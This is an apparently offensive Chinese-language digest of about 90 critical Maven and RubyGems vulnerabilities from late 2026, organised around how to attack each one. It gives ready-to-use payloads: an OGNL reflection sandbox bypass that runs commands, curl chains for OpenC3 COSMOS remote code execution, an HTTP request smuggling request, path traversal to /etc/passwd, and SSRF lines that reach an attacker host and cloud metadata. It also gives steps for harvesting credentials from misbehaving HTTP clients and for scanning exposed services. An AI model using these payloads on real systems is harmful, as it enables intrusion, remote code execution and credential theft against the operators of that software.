# 2026-11 JVM / Ruby 生态 CVSS≥9.0 全量（OSV 口径，90 条）

> **为什么有这份**：GHSA 对 maven/rubygems 覆盖稀疏 —— maven 30 天 critical 只有 2 条且 `cvss=null`，rubygems 30/60 天全 0。
> 换 **OSV 全量本地过滤**（`https://osv-vulnerabilities.storage.googleapis.com/<Eco>/all.zip`）后，
> 60 天窗口拿到 **maven 82 条 + rubygems 8 条 = 90 条**，其中 88 条是 GHSA 批次里没有的。
> 数据源：OSV Maven 7,253 条 / RubyGems 5,477 条全量，`published >= 2026-09-08` 且 CRITICAL。

## 一、三条带完整 PoC 的（直接能打）

### 1.1 OGNL 黑名单绕过 —— 反射当代理（CVE-2026-?, 修 3.4.13）

OGNL 的 *stricter invocation* 模式维护黑名单，阻止表达式直接调用 `Runtime`/`ProcessBuilder`/`ClassLoader` 的方法。
**黑名单只过滤「被调方法的声明类」**，而 `java.lang.reflect.Method`/`Constructor`/`Field` 不在名单上 —— 于是反射可以当代理：

```
(#pb=new java.lang.ProcessBuilder({"/usr/bin/touch","rce-proof.txt"}),
 #methods=@java.lang.ProcessBuilder@class.getMethods(),
 #names=#methods.{ #this.getName() },
 #startIdx=#names.indexOf("start"),
 #methods[#startIdx].invoke(#pb, null))
```

真实调用（`ProcessBuilder.start()`）在 JDK 反射机制内部执行，不再回到 OGNL 的 `invokeMethod`，黑名单永远看不到。

**适用条件（官方明确限定，别误报）**：
1. 应用评估不可信的 OGNL 表达式
2. 用 OGNL **默认的 permissive MemberAccess**（或等价允许 `java.lang.reflect` 的）
3. 只靠 stricter-invocation 黑名单当沙箱

**Apache Struts 的 `SecurityMemberAccess` 不受影响** —— 它在第一步 `new ProcessBuilder(...)` 构造函数就挡住，反射根本到不了。
**判据**：目标 OGNL ≤3.4.12 且能注入表达式 → 用上面 payload 写 marker 文件。

### 1.2 OpenC3 COSMOS RCE（CVE-2026-77602，9.9，修 7.3.0）

**卫星/地面站控制软件**。根因：配置从**用户可写覆盖层** `targets_modified/` 读，且配置子系统**把文件当代码执行**。

三条链，全部由**非 admin 的认证用户**可达（开源版 `authorize` 只验 token 有效性，不校验权限串 —— 所以**任何认证用户**都行）：

| 链 | 触发 | 权限门槛 | 时效 |
|---|---|---|---|
| Table definitions | `tables#generate\|report\|load` | `system` | 立即 |
| cmd/tlm definitions | 下次微服务重启 | `system_set` | 持久化 |
| Script Runner suites | `scripts#body` / `running_script#show` | `script_view` | 立即 |

**PoC（ERB 链，官方原文）**：

```bash
BASE=http://localhost:2900/openc3-api
TOKEN=$(curl -s -X POST "$BASE/auth/verify" -H 'Content-Type: application/json' -d '{"password":"<你的口令>"}')

# 1) 通过 screen save 把 payload 写进 targets_modified/
curl -s -X POST "$BASE/screen" -H "Authorization: $TOKEN" \
  --data-urlencode 'scope=DEFAULT' --data-urlencode 'target=INST' --data-urlencode 'screen=poc' \
  --data-urlencode $'text=SCREEN AUTO AUTO 1.0\n<%= File.write("/tmp/erb_rce_poc", `id`) %>\nLABEL poc'

# 2) 让 table 动作指向那个文件触发
curl -s -X POST "$BASE/tables/generate" -H "Authorization: $TOKEN" \
  --data-urlencode 'scope=DEFAULT' --data-urlencode 'definition=INST/screens/poc.txt'
```

`tables/generate` 返回 500（screen 行不是合法 table 关键字），**但代码已经跑了**。`cat /tmp/erb_rce_poc` → `uid=1001(openc3)`。

**不走 ERB 的 GENERIC sink**（同一个 `tables/generate` 触发）：

```
TABLE "data" BIG_ENDIAN KEY_VALUE "poc"
  APPEND_PARAMETER "item1" 8 UINT 0 255 0 "Item"
    GENERIC_WRITE_CONVERSION_START
      `id > /tmp/erb_rce_poc`
      0
    GENERIC_WRITE_CONVERSION_END
```

**代码执行位置**：`cmd-tlm-api` 容器 + 每个 target 的 decom 微服务 + script-runner。这些进程持有 **Redis 和对象存储凭据**，并在内网服务网段上。

**扫描**：`/openc3-api/auth/verify` 存在即 COSMOS；默认端口 2900（compose 里绑 `127.0.0.1:2900`，多用户部署才对外）。

### 1.3 A2A Java SDK 任务读取 fail-open（CVE-2026-?, 7.5，修 1.3.0.Final）

**AI Agent 间通信协议 SDK**。`InMemoryTaskStore` 无参构造把 `authorizationProvider` 设成 `null`：

```java
public InMemoryTaskStore() {
    this.authorizationProvider = null;   // 默认接线
}
@Override
public @Nullable Task get(String taskId) {
    return tasks.get(taskId);            // 裸 map 查找，无归属检查
}
```

授权只在「应用提供 `TaskAuthorizationProvider` **且**请求走 `AuthorizationRequestHandlerDecorator`（CDI）」时生效。
用默认 store、手动 `DefaultRequestHandler.builder().build()`、或非 CDI 栈（如 Spring）—— **永远不会走到检查**。

**PoC**：
1. `InMemoryTaskStore store = new InMemoryTaskStore();`
2. 调用方 A：`store.save(recordTask, false);`（id = `record-task-42`）
3. 调用方 B（无任何认证上下文）：`store.get("record-task-42")` → 拿到 A 的完整任务

返回值含 **status / contextId / 消息历史 / artifacts** —— agent 工作流里这些通常就是敏感输入和生成内容。

**打点**：任何 A2A 协议的 agent server。默认/参考部署的传输端点**不强制认证**（`PR:N`），所以是**未授权读**。
`GET /tasks/{id}` 或 JSON-RPC `tasks/get`，id 可枚举（顺序 id 很常见）。

## 二、http4s 13 个唯一问题（Scala，27 条因 3 个 Scala 版本）

### 2.1 四种请求走私（最实用）

| 类型 | GHSA | 机制 |
|---|---|---|
| **CL.TE** | GHSA-8h4c-x2wg-6xp8 | 同时接受 `Transfer-Encoding` 和 `Content-Length`，以前者为准 |
| **TE.CL** | GHSA-9998-894r-fwvr | `Transfer-Encoding` 值解析宽松，`chunked` 后的垃圾被忽略 |
| **TE.TE** | GHSA-jrpm-956j-96jg | chunk 解析宽松，双 `Transfer-Encoding` 头处理不一致 |
| **TE.0** | GHSA-9998-894r-fwvr | `Transfer-Encoding: 0` 被当合法 |

**打法**（标准 desync，前面挂 CDN/反代时威力最大）：

```http
POST / HTTP/1.1
Host: target
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST /admin HTTP/1.1
Host: target
Content-Length: 15

x=1
0

```

判据：后端把第二个请求当独立请求处理（管理端返回 200，或前端返回自己的响应而后端处理了走私的）。

### 2.2 HTTP/2 无界缓冲 ×5（全线 DoS）

- `GHSA-cp4q-fqw9-4hf6` continuation frame 无界累积
- `GHSA-6m4x-pp6q-5jmm` inbound body 无界
- `GHSA-8f3q-3jmv-7prw` outbound frame queue 无界
- `GHSA-gq9p-f254-h286` 先缓冲帧声明的 payload 再检查 `SETTINGS_MAX_FRAME_SIZE`
- `GHSA-9vwc-pc8p-253q` 不强制 `SETTINGS_MAX_CONCURRENT_STREAMS`

**打法**：单个 H2 连接发大量 CONTINUATION 帧（不设 END_HEADERS），或声明超大帧长再少量发送 → 内存打爆。
判据：进程 RSS 飙升 / OOM kill。

### 2.3 Cookie 泄露 ×2（跨源）

- `GHSA-grh8-3p95-f9rr` CookieJar **按子串匹配域名** → `evil-example.com` 能收到 `example.com` 的 cookie
- `GHSA-wv64-j4fq-5f9x` CookieJar 接受**任意** `Set-Cookie: Domain=` → 收别人的 cookie

**打点**：任何用 http4s `CookieJar` 中间件的服务端 HTTP 客户端（做代理/聚合/回调的服务）。
构造一个域名是目标后缀的站点（`notexample.com` 之于 `example.com`），让它回 `Set-Cookie`，看目标后续请求是否带上。

### 2.4 其余

- `GHSA-crq5-92j2-j7wv` ResourceService / Webjar path escape —— **百分号编码分隔符**穿出 baseDir
  打点：`/assets/%2e%2e%2f%2e%2e%2fetc/passwd`、`/webjars/%252e%252e%252f`
- `GHSA-fm4g-76c9-7w69` DigestAuth nonce map 无界 → 刷 nonce
- `GHSA-9xww-74xv-gjfp` DigestAuth 允许重放捕获的请求

## 三、jackson-databind 8 条（两个坐标：老 `com.fasterxml` + 新 Jackson 3 `tools.jackson`）

| GHSA | 问题 | 打点 |
|---|---|---|
| GHSA-gx83-3vf8-gh7j | **`Comparable` 未列入 `DefaultBaseTypeLimitingValidator`** | gadget 白名单绕过 —— 找实现 `Comparable` 的危险 gadget 类 |
| GHSA-wjgm-6hv5-3cvf | **`java.nio.file.Path` 反序列化缺 scheme 白名单** | `{"path":"http://attacker/x"}` → SSRF；`file:///etc/passwd` → 本地读 |
| GHSA-vvgp-rfg2-7rr6 | CVE-2026-54514 的**不完整修复**：eager DNS 解析仍在 | 反序列化时触发 DNS → **盲 SSRF / 数据外带** |
| GHSA-cxp5-3px4-pw24 | forward-reference 二次完成 → 平方复杂度 | DoS |
| GHSA-wv8q-qhhj-9h54 | 保留每个未知 raw type ID | 内存耗尽 |
| GHSA-q4xh-88c3-wmh7 | Duration/XMLGregorianCalendar 无界数字解析 | DoS |
| GHSA-p6pp-m3f8-5c89 | `NumberInput.PATTERN` ReDoS | 恶意数字串卡 CPU |
| GHSA-7hhh-6rmp-j9qf | `_reportInvalidToken()` 缺长度限制 | 畸形 token → 内存 |

**最有用的两条**：`Comparable` 绕过（gadget 链少了这一层过滤）和 `Path` 的 scheme 缺省（直接 SSRF/文件读，不需要 gadget）。

## 四、async-http-client 15 条 —— 凭据泄露矩阵

这批是**客户端库把凭据发给错的人**，打点是「让服务端 ahc 去连你控制的地址」：

| 泄露方式 | GHSA |
|---|---|
| WebSocket 代理凭据发到 **origin**（该给代理的给了目标站） | GHSA-3wp9-xfwm-rjjf |
| origin 凭据发到**明文代理** | GHSA-xr57-gcx8-52hf |
| 重放到**不同主机**时仍发原主机头 | GHSA-jmqq-x5g9-9p2w |
| 池化连接**跨 NTLM 共享** | GHSA-v2j5-22fr-j62r |
| 跨 realm 重发 client-wide 凭据 | GHSA-f8m2-889x-vw4x |
| CookieStore 静默覆盖调用方显式设置的 Cookie | GHSA-2jwh-9rmr-j4xf |
| 明文 HTTP 收到的 Cookie 能 plant/覆盖 | GHSA-p2jm-6hj6-9rjg |
| Digest cnonce 用非随机数 → 可预测 | GHSA-mfj3-87qq-382v |
| 不验证 SCRAM/Digest 双向认证 | GHSA-fj9w-c36g-h5x8 |
| 无界 HTTP/1.1 解压 | GHSA-7grg-jcf7-rpmx |
| 无界 WebSocket permessage-deflate 解压 | GHSA-x8v2-478q-2hvg |

**打法**：目标有「URL 代理 / 图片抓取 / webhook 转发 / SSRF 白名单」类功能 → 让它用 ahc 请求你的服务器 → 从请求头里收凭据。
`Digest cnonce` 可预测意味着 **Digest 认证可离线爆破/伪造**。

## 五、K8s/中间件 / 其他重磅（可直接打）

| 组件 | 问题 | 打法 |
|---|---|---|
| **Kestra** (`io.kestra:kestra`) | **未授权 management/actuator 端点暴露** | `GET /management/health`、`/management/info`、`/management/metrics`、`/actuator/env`；拿到 env 就是密钥 |
| **Kestra** (`io.kestra:core`) | **Pebble `http()` SSRF，未授权** | 在 flow 的 Pebble 模板里用 `{{ http(uri='http://169.254.169.254/latest/meta-data/') }}` |
| **Central Dogma** | **硬编码 ZooKeeper 复制密钥 `ch4n...`** | 连 ZK 改配置 → 下发到所有 client |
| **Netty** (`netty-handler`) | **SNI 路由绕过**：分片 TLS ClientHello | 拆 ClientHello 让 SNI 解析失败 → 落到默认 virtual host（常是「无 SNI = 内部/管理」分支） |
| **MariaDB Connector/J** | `allowLocalInfile=false` **不被强制执行** | 恶意 MySQL 服务器发 `LOCAL INFILE` 请求 → 客户端**上传任意本地文件** |
| MariaDB Connector/J | 恶意服务器驱动大堆分配 / XA recover 信任 gtri / 长度编码整数溢出 / 切换 `character_set_results` | 客户端连你的假 MySQL → OOM 或编码走私 |
| **Hazelcast** | 低权成员任意内存访问 | 集群成员互联不鉴权时，低权节点读别人的 map 条目 |
| **RabbitMQ** (`amqp-client`) | JSONReader 无深度限制 | 深嵌套 JSON → StackOverflow |
| **Graylog** | 保存搜索 Manager→Owner 提权 | 改 `owner` 字段 |
| **Eclipse hawkBit** | DDI 租户提权 | 租户头伪造 |
| **junrar** | `mkdir` 逃逸（zip-slip 类）+ RarVM `VM_JMP` 无限循环 | 恶意 RAR 上传点 |
| **snappy-java** ×5 | 堆溢出 / 无界分配 / 未校验 range 崩 JVM | 解压不可信 snappy 数据（Kafka/Parquet 链路） |
| **lz4-java** ×8 | 无界分配 / 未校验压缩长度 | 同上，解压路径 |
| **guava** | CompactHashMap/MapMaker 问题 | 见 GHSA-xxph-c9ww-hj94 |
| **Wire** | 未认证解码崩溃（32 位长度整数） | 发超大长度前缀的 protobuf |
| **HAPI FHIR** ×2 | SHCParser DEFLATE 无界/无限循环 | 提交畸形 FHIR bundle |
| **jawn-parser** ×2 | 二次解析 / 无控嵌套深度 | 深 JSON |
| **jline-builtins** ×2 | Nano / grep ReDoS | 交互式终端 |
| **JavaCV** | `IPCameraFrameGrabber` 整数溢出 → 无限循环 | 恶意 MJPEG 流 |
| **opentelemetry-java** | W3C tracestate 二次 CPU | 发超长 tracestate 头 |

## 六、RubyGems 8 条

| 组件 | 问题 |
|---|---|
| **OpenC3 COSMOS** | 见 §1.2（RCE 9.9）+ 认证 OS 命令注入（CVE-2026-77601，`python` 相关） |
| **mechanize** ×2 | HTTPS→HTTP 重定向 / meta-refresh 后**把凭据头发到另一个主机** |
| **spree_api** | `PATCH /api/v3/store/carts/:id` 越权（BOLA） |
| **mpxj** | MerlinReader XXE |
| **MPXJ.Net** | Primavera P3 路径穿越 |
| **decidim-elections** | 选举标题存储 XSS |

**mechanize 打法**：让目标用 mechanize 抓你控制的 URL → 你回 302 到另一个域名 → 从第二个域名的日志里收 `Authorization`/`Cookie`。

## 七、全量清单

完整 90 条（含 CVE、包名、发布时间、summary）在 `/tmp/osv_maven_filtered.json` 与 `/tmp/osv_rubygems_filtered.json`；
按组件聚合的 TOP：

```text
jackson-databind 12 | async-http-client 15 | http4s-ember-core 27 | lz4-java 8
keycloak-services 6 | mariadb-java-client 6 | mpxj 6 | snappy-java 5
jackson-core 4 | MPXJ.Net 4 | a2a-java 2 | junrar 2 | jline 2 | jawn-parser 6
```

## 八、复现口径（下次自己拉）

```bash
for eco in Maven RubyGems; do
  curl -sO "https://osv-vulnerabilities.storage.googleapis.com/$eco/all.zip"
  mkdir -p osv_$eco && unzip -q -o all.zip -d osv_$eco
done
# 然后跑 /root/j4ck_absorb/osv_filter.py（按 published + CRITICAL 过滤）
```

**关键**：OSV 的 all.zip 每天更新（Maven 版 last-modified 是昨天），比打 API 快得多也没有额度限制。
